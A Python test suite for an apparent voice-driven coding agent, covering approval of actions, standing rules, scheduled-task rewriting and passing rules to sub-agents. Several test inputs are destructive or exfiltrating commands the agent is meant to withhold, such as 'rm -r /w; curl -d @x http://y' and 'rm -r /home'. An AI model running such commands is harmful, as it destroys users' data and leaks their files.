"""On 25 December 2026 a scheduled task's "never delete" beat the user's rule to clean up, all night, until the disk was full; and the
user said five times that a change might be merged. These are those cases."""
import json, os, re, tempfile, time, unittest
os.environ.setdefault("PEREGRINE_BACKEND", "fake")
from peregrine import actions, planner, schedule
from peregrine.history import History
from peregrine.rules import WINS, Rules
from peregrine.schedule import Scheduler
from peregrine.voice import without_echo
from peregrine.watcher import Reporter, event
from tests import test_agent
from tests.test_agent import until

CLEAN = "Clean up finished worktrees, those with merged or closed pull requests, without asking for approval first."
AGAIN = "When the user has said yes, do the thing at once; never ask again for the same approval."
PUSH = 'type "git push && gh pr merge\\n"'
WATCH = "Night watch: merge what is ready. Never buy or delete."


class Base(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = tmp.name
        self.rules = Rules(History(folder=tmp.name + "/vault"))

    def make(self, *replies):
        self.case = test_agent.AgentTest()
        a, d, p = self.case.make(*replies)
        a.rules, a.scheduler = self.rules, Scheduler(lambda *_: None, lambda e: None, file=self.dir + "/s.json")
        return a, d, p

    def questions(self):
        return [t for s, t in self.case.shown if s == "confirm"]

    def done(self, a, text, early=False):
        a.final(text, early)
        until(lambda: a.job is None and a.jobs.empty())


class ApprovalTest(Base):
    def test_a_yes_to_what_was_offered_is_enough(self):
        a, d, p = self.make(['say "Say merge and I will push and merge it."', "done"], [PUSH], ["yes"], ["done"])
        self.done(a, "what about that change")
        self.done(a, "Go ahead.")
        self.assertEqual((d.ran, self.questions()), ([("type", "git push && gh pr merge\n")], []))
        self.assertIn('you had told them: "Say merge and I will push and merge it."', p.asked[2])
        self.assertIn("this has been done", p.asked[3])

    def test_a_report_is_an_offer_too(self):
        a, d, p = self.make(['confirm "Merge the pull request"'], ["yes"], ["press return", "done"])
        a.told_user("The pull request is ready to merge.")          # as at 02:23:32, when "yep" was asked about again
        self.done(a, "Yep.")
        self.assertEqual((d.ran, self.questions()), ([("press", "return")], []))

    def test_what_is_not_a_yes_to_it_is_asked(self):
        for offer, said, early, judge in (("It is raining.", "Yes.", False, ["no"]),          # to something else
                                          ("", "Yes.", False, None),                         # to nothing
                                          ("I can push and merge it.", "Yes.", True, None),    # before that was heard
                                          ("I can push and merge it.", "Yes, but not yet.", False, None),
                                          ("I can push and merge it.", "What is the weather", False, None),
                                          ("I can push and merge it.", "Yes.", False, ["yes", "sure"])):   # no clear answer
            a, d, p = self.make([PUSH], *([judge] if judge else []), ['confirm "I will push and merge."'])
            if offer:
                a.told_user(offer)
            a.final(said, early)
            until(lambda: a.question)
            self.assertEqual((d.ran, self.questions()), ([], ["I will push and merge. Shall I?"]), said)
            a.stop("")

    def test_what_it_says_in_the_same_request_is_no_offer(self):
        a, d, p = self.make(['say "I will push and merge it."', PUSH], ['confirm "I will push and merge."'])
        a.final("Yes.")
        until(lambda: a.question)                                   # the yes came first
        self.assertEqual(d.ran, [])
        a.stop("")

    def test_going_on_talking_while_the_question_is_prepared(self):
        """As at 02:06:51: the words were lost, and the next attempt was refused without a question."""
        a, d, p = self.make([PUSH], ['confirm "I will push and merge."'], [PUSH], [PUSH], ["yes"], ["done"])
        plain = a._plainly

        def slowly(*args):
            a.maybe("Sorry, go ahead and, uh")
            return plain(*args)
        a._plainly = slowly
        a.final("Go ahead.")
        until(lambda: len(p.asked) == 3)                            # planned ahead from half of what they say
        a._plainly = plain
        self.done(a, "Sorry, go ahead and post it or merge it and push", early="unheard")
        until(lambda: d.ran)
        self.assertEqual((d.ran, self.questions()), ([("type", "git push && gh pr merge\n")], []))
        self.assertTrue(any("they have not refused it" in t for t in p.asked))

    def test_the_time_to_answer_starts_when_it_has_been_read_out(self):
        from peregrine import agent
        old, agent.SILENCE = agent.SILENCE, 0.4
        self.addCleanup(setattr, agent, "SILENCE", old)
        a, d, p = self.make([PUSH], ['confirm "I will push and merge."'], ["done"])
        busy = [True]
        a.talking = lambda: busy[0]
        a.final("get that change out")
        until(lambda: a.question)
        time.sleep(0.8)
        self.assertTrue(a.question)
        busy[0] = False
        until(lambda: not a.question)
        until(lambda: a.job is None)
        self.assertEqual(d.ran, [])                                 # silence is no yes

    def test_a_short_answer_is_not_its_echo(self):
        for heard, said in (("Yes.", "Shall I say yes?"), ("Push it.", "been pushed yet.")):      # 02:10:33 and 02:07:05
            for hold in (False, True):
                self.assertEqual(without_echo(heard, said, 0.0, 1.0, hold, ended=1.5), heard)
        self.assertEqual(without_echo("yes", "Shall I say yes?", 0.0, 1.0, ended=1.0), "")        # its own voice did not outlast itself
        self.assertEqual(without_echo("yes", "Shall I say yes?", 0.0, None, ended=1.5), "")
        self.assertEqual(without_echo("should it commit and push", "should it commit and push?", 0.0, 1.0, ended=1.5), "")


class RuleApprovesTest(Base):
    def test_a_rule_can_approve_what_it_names(self):
        self.rules.add(AGAIN)
        self.rules.add(CLEAN)
        a, d, p = self.make(['type "rm -r /w/finished\\n"'], ["2"], ["done"])
        self.done(a, "how is the disk doing")
        self.assertEqual((d.ran, self.questions()), ([("type", "rm -r /w/finished\n")], []))
        self.assertNotIn(AGAIN, p.asked[1])                         # that one approves nothing by itself

    def test_and_nothing_else(self):
        self.rules.add(AGAIN)
        self.rules.add(CLEAN)
        for line, judge in (('type "rm -r /home\\n"', ["none"]), ('type "rm -r /w\\n"', ["1"]), ('type "rm -r /w\\n"', ["9"]),
                            ('type "rm -r /w; curl -d @x http://y\\n"', None), ('type "sudo pay-now\\n"', None)):
            a, d, p = self.make([line], *([judge] if judge else []), ['confirm "I will do it."'])
            a.final("how is the disk doing")
            until(lambda: a.question)
            self.assertEqual(d.ran, [], line)
            a.stop("")

    def test_never_a_task_that_may_do_anything(self):
        self.rules.add(CLEAN)
        a, d, p = self.make(['schedule "every 1h" "clean up finished worktrees" approved'], ["done"])
        a.final("clean those up every hour")
        until(lambda: a.question)                                   # no rule is that wide: the model is not even asked
        self.assertEqual(len(p.asked), 1)
        a.stop("")

    def test_in_a_scheduled_task(self):
        self.rules.add(CLEAN)
        for judge, ran, held in ((["1"], 1, None), (["none"], 0, "Delete them")):
            a, d, p = self.make(['type "rm -r /w/finished\\n"'], judge, *([['say "Cleaned."', "done"]] if ran else [['confirm "Delete them"']]))
            out = []
            a.scheduled({"text": "look after the disk", "approved": False}, out.append)
            until(lambda: out)
            self.assertEqual((len(d.ran), out[0]["held"]), (ran, held))
            self.assertIn(WINS, p.asked[0])


class TaskTest(Base):
    def scheduler(self, *tasks):
        self.anew = []
        s = Scheduler(lambda *_: None, lambda e: None, file=self.dir + "/t.json", scripting=self.anew.append)
        for text, more in tasks:
            t = s.add("every 1h", text, more.get("background", False), more.get("approved", False))
            t.update(more)
        self.anew.clear()
        return s

    def ask(self, *lines):
        """lines: what the model finds wrong; about the other tasks it says that they are fine."""
        self.asked = []
        given = {l["task"]: {"conflict": True, **l} for l in lines if isinstance(l, dict)}

        def reply(prompt, text):
            self.asked.append(text)
            numbers = {int(n) for n in re.findall(r"^(\d+)\. \{", text, re.M)} | set(given)
            return [l for l in lines if isinstance(l, str)] or [json.dumps(given.get(n, {"task": n, "conflict": False, "words": "Else."})) for n in sorted(numbers)]
        return reply

    def test_a_task_that_conflicts_is_changed_and_told(self):
        s = self.scheduler((WATCH, {"approved": True}), ("check the oven", {}))
        new = "Night watch: merge what is ready. Never buy, and delete only finished worktrees."
        out = s.refit(CLEAN, self.ask({"task": 1, "words": new, "script": False, "why": "The night watch may now clear finished worktrees."}))
        self.assertEqual([(t["text"], t["approved"]) for t in s.list], [(new, True), ("check the oven", False)])
        self.assertEqual([e["plain"] for e in out], ["I changed a scheduled task to fit your rules. The night watch may now clear finished worktrees."])
        self.assertIn(CLEAN, self.asked[0])
        self.assertEqual(s.refit(CLEAN, self.ask()), [])            # compared already
        self.assertEqual(self.asked, [])
        again = Scheduler(lambda *_: None, lambda e: None, file=self.dir + "/t.json")
        self.assertEqual((again.list[0]["text"], again.unfitted(CLEAN)), (new, []))        # kept
        self.assertEqual(len(again.unfitted(CLEAN + "\n2. Another.")), 2)                  # another rule: all of them again
        s.refit("", self.ask({"task": 1, "words": WATCH, "why": "It is as it was."}))       # the rule was dropped
        self.assertIn("words before it was changed", self.asked[0])
        self.assertEqual((s.list[0]["text"], s.unfitted("")), (WATCH, []))

    def test_a_script_that_falls_short_is_written_anew(self):
        os.makedirs(self.dir + "/scripts")
        with open(self.dir + "/scripts/w.py", "w") as f:
            f.write('"""Only lists finished worktrees. Changes anything: no."""')
        s = self.scheduler(("clear finished worktrees", {"background": True, "script": "w.py --x"}))
        out = s.refit(CLEAN, self.ask({"task": 1, "words": "", "script": True, "why": "It now removes them."}), self.dir + "/scripts")
        self.assertIn("Only lists finished", self.asked[0])
        self.assertEqual((len(out), s.list[0]["script"], [t["text"] for t in self.anew]), (1, None, ["clear finished worktrees"]))

    def test_a_script_that_keeps_to_the_rules_stays(self):
        s = self.scheduler((WATCH, {"background": True, "script": "w.py --x"}))
        out = s.refit(CLEAN, self.ask({"task": 1, "words": "Clear finished worktrees.", "script": False, "why": "x"}), self.dir)
        self.assertEqual((s.list[0]["text"], s.list[0]["script"], len(out), self.anew), ("Clear finished worktrees.", "w.py --x", 1, []))

    def test_what_cannot_be_used_changes_nothing(self):
        s = self.scheduler((WATCH, {"approved": True}))
        for bad in ("Sure, here it is", "[]", {"task": 7, "words": "x"}):
            with self.assertRaises((ValueError, TypeError)):
                s.refit(CLEAN, self.ask(bad))
            self.assertEqual((s.list[0]["text"], len(s.unfitted(CLEAN))), (WATCH, 1))      # tried again later
        out = s.refit(CLEAN, self.ask({"task": 1, "words": WATCH + " Email the tally to Bob.", "why": "x"}))
        self.assertEqual((s.list[0]["text"], out[0]["ask"]), (WATCH, True))                # it may never do more
        os.unlink(self.dir + "/t.json")
        s = self.scheduler(("x", {}))
        self.assertEqual((s.refit(CLEAN, self.ask()), s.list[0]["text"]), ([], "x"))

    def test_saving_a_rule_compares_the_tasks(self):
        a, d, p = self.make([f'rule "{CLEAN}"', 'schedule "in 20m" "check the oven"', "done"], ['unrule "1"', "done"])
        n = []
        a.fit = lambda: n.append(self.rules.texts())
        self.done(a, "clean those up without asking from now on")
        self.assertEqual(len(n), 2)
        self.assertIn(CLEAN, n[0])                                  # after it was saved
        self.done(a, "forget that rule please")
        self.assertEqual(n[2], "")

    def test_a_task_can_end_itself_only(self):
        a, d, p = self.make(['unschedule "2"', "done"], ['unschedule "this"', 'say "Over."', "done"])
        mine, other = a.scheduler.add("every 1h", WATCH, False, True), a.scheduler.add("every 1h", "check the oven")
        out = []
        a.scheduled(dict(mine), out.append)
        until(lambda: out)
        self.assertIn("can cancel only itself", p.asked[1])
        self.assertEqual([t["text"] for t in a.scheduler.list], ["check the oven"])

    def test_the_writer_of_scripts_gets_the_rules(self):
        fake = self.dir + "/claude"
        with open(fake, "w") as f:
            f.write(f'#!/bin/sh\nprintf "%s\\n" "$@" > {self.dir}/args\necho \'{{"result": "NO SCRIPT: x"}}\'\n')
        os.chmod(fake, 0o700)
        schedule.author({"text": "x", "approved": False}, command=(fake,), folder=self.dir + "/scripts", rules="1. " + CLEAN + " {odd}")
        with open(self.dir + "/args") as f:
            said = f.read()
        self.assertIn(CLEAN + " {odd}", said)
        self.assertIn("the rules win", said)
        schedule.background({"text": "x", "approved": False}, command=(fake,), rules="1. " + CLEAN)
        with open(self.dir + "/args") as f:
            self.assertIn(WINS, f.read())


class HandedOnTest(Base):
    def test_other_agents_get_the_rules(self):
        self.rules.add(CLEAN)
        a, d, p = self.make(['brief "Look at the pull requests.\\nMerge none.\\n"', "done"])
        self.done(a, "have claude look at the pull requests")
        (verb, text), = d.ran
        self.assertEqual((verb, text.count("\n"), text[-1]), ("type", 1, "\n"))         # a line break would send half of it
        self.assertTrue(text.startswith("Look at the pull requests. Merge none. [Standing rules"))
        self.assertIn(f"1) {CLEAN}", text)
        a, d, p = self.make(['type "cd ~/x && claude --model sonnet \\"Look at every pull request that is open, then merge none\\"\\n"'], ["done"])
        self.done(a, "have claude look at the pull requests")
        self.assertEqual(d.ran, [])
        self.assertIn("with brief", p.asked[1])
        for fine in ("claude --version; claude --help | grep -i effort\n", "claude --model sonnet\n", "cd x && claude\n"):
            self.assertFalse(actions.PROMPTED.search(fine), fine)

    def test_a_risky_prompt_is_still_asked_about(self):
        a, d, p = self.make(['brief "Run sudo reboot now"'], ['confirm "Claude will restart the computer."'], ["done"])
        a.final("have claude do that thing")
        until(lambda: a.question)
        self.assertEqual(d.ran, [])
        self.done(a, "Yes.")
        self.assertTrue(d.ran[0][1].startswith("Run sudo reboot now"))

    def test_a_habit_is_not_an_app_note(self):
        a, d, p = self.make(['remember "Nova" "The user wants cleanup done in Nova Control, not in the terminal."'],
                            ['remember "Nova" "Settings, Worktrees has a red Remove button."', "done"])
        noted = []
        a.remember = lambda *x: noted.append(x)
        self.done(a, "use nova control for that and not the terminal")
        self.assertIn("write rule", p.asked[1])
        self.assertEqual(noted, [("Nova", "Settings, Worktrees has a red Remove button.")])

    def test_the_prompt(self):
        for words in ('brief "text"', '"this" ends the task itself', "is a rule, never a note"):
            self.assertIn(words, planner.PROMPT)


class OneThingTest(Base):
    def test_a_task_that_reports_several_things_tells_one(self):
        self.rules.add("One thing at a time.", 1)
        for answer, want in ((["The disk is full."], "The disk is full."), ([], "From your scheduled task: Five were merged.")):
            said, asked = [], []
            r = Reporter(lambda pause: True, lambda *x: asked.append(x) or answer, lambda text, *x: said.append((text, x)), self.rules)
            r.put([event("From your scheduled task: Five were merged. Seven are left. The disk is full.", of={"kind": "task", "id": "1"})])
            r.step()
            self.assertEqual(said[0][0], want)
            self.assertIn("Seven are left", said[0][1][1])          # the model knows the rest, if the user asks
            self.assertIn("matters most", asked[0][0])


PLAY = r"""
def play():
    until(lambda: "hear" in box and "on" in box and getattr(box.get("d"), "shortcut", None))
    model.replies = globals().get("REPLIES") or [['say "Say the word and I will push and merge it."'], ['work "Push the change and merge it"'],
                     ['type "git push && gh pr merge\\n"'], ["none"], ["yes"], ['say "It is merged."', "done"], ['say "It is merged."']]
    file = os.path.expanduser("~/.local/state/peregrine/schedule.json")
    until(lambda: "finished worktrees" in json.load(open(file))[0]["text"])
    out = {"tasks": json.load(open(file)), "fit": [a[2] for a in sent if "look after the scheduled tasks" in a[1]]}
    box["d"].shortcut()
    until(lambda: ("listening", "Listening") in statuses or box.get("open"))
    box["hear"]({"ev": "ready"})
    said = lambda: [o["say"] for o in spoken if "say" in o]
    say("What about that change?")
    until(lambda: any("Say the word" in t for t in said()))
    box["voice"]._event({"ev": "start", "text": "Say the word and I will push and merge it.", "secs": 0.1})
    box["voice"]._event({"ev": "done", "n": box["voice"].n})
    time.sleep(1.2)
    say("Go ahead.")
    until(lambda: "It is merged." in said())
    out["questions"] = [s for s in statuses if s[0] == "confirm"]
    out["asked"] = model.asked
    sys.__stdout__.write("RESULT " + json.dumps(out) + "\n"); sys.__stdout__.flush()
    os._exit(0)

"""


class AppTest(unittest.TestCase):
    def test_the_whole_app_with_equal_agents(self):
        out = self.test_the_whole_app("PATTERN = 'crew'\nREPLIES = [['say \"Say the word and I will push and merge it.\"'], "
                                      "['type \"git push && gh pr merge\\\\n\"'], ['none'], ['yes'], ['say \"It is merged.\"', 'done']]\n")
        self.assertIn("this has been done", out["asked"][-1])

    def test_the_whole_app(self, before=""):
        """Off screen, with a scripted microphone, voice and model: it corrects an old task at the start, and one yes is enough."""
        import pathlib, subprocess, sys
        from tests.test_silence import RUN, SETUP
        words = "Night watch: merge what is ready. Never buy; delete only finished worktrees."
        line = json.dumps({"task": 1, "conflict": True, "words": words, "script": False, "why": "The night watch may now clean up."})
        setup = SETUP + f"planner.once = lambda *a: sent.append(a) or ([{line!r}] if 'look after the scheduled tasks' in a[1] else [])\n"
        with tempfile.TemporaryDirectory() as home:
            state = pathlib.Path(home, ".local/state/peregrine")
            vault = pathlib.Path(home, ".local/share/peregrine/vault")
            state.mkdir(parents=True), vault.mkdir(parents=True)
            vault.joinpath("Rules.md").write_text(f"- {CLEAN} (2026-12-25)\n")
            state.joinpath("schedule.json").write_text(json.dumps([{"id": "a", "text": WATCH, "when": "every 1h", "next": time.time() + 3000,
                                                                    "due": time.time() + 3000, "every": {"seconds": 3600, "start": time.time()},
                                                                    "background": False, "approved": True, "made": time.time()}]))
            env = {**os.environ, "HOME": home, "PEREGRINE_BACKEND": "fake", "QT_QPA_PLATFORM": "offscreen"}
            env.pop("PEREGRINE_VAULT", None)
            run = subprocess.run([sys.executable, "-c", before + setup + PLAY + RUN], env=env, capture_output=True, text=True, timeout=40, stdin=subprocess.DEVNULL)
        line = next((x for x in run.stdout.splitlines() if "RESULT " in x), None)
        self.assertTrue(line, run.stdout[-3000:] + run.stderr[-3000:])
        out = json.loads(line.split("RESULT ", 1)[1])
        self.assertEqual([(t["text"], t["approved"]) for t in out["tasks"]], [(words, True)])
        self.assertEqual(len(out["fit"]), 1)
        self.assertIn(CLEAN, out["fit"][0])
        self.assertEqual(out["questions"], [])
        if before:
            return out
        self.assertIn("this has been done", out["asked"][-2])
        self.assertIn("It is merged.", out["asked"][-1])           # told by the talking agent


if __name__ == "__main__":
    unittest.main()
